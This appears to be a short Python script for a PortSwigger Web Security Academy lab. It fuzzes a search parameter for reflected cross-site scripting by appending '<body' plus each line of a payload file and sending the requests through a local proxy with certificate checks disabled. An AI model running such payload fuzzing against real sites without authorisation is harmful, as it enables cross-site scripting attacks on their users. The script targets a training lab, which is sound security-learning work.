import requests
import hashlib
import base64
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
def base64_encode(data):
    return base64.b64encode(data.encode()).decode()
proxies = {
    'http': 'http://127.0.0.1:8080',
    'https': 'http://127.0.0.1:8080',
}
file = open('payload.txt', 'r')
payload = [line.strip() for line in file.readlines()]
file.close()
def brute_force(url, hashed_passwords):
        for line in payload:
            pay =f"{url}<body {line}"
            response = requests.get(pay,proxies=proxies, verify=False)
            print(f"Trying the url {pay}")

brute_force("https://0a1600fc04ca80bc812a8ee500b600c9.web-security-academy.net/?search=", payload)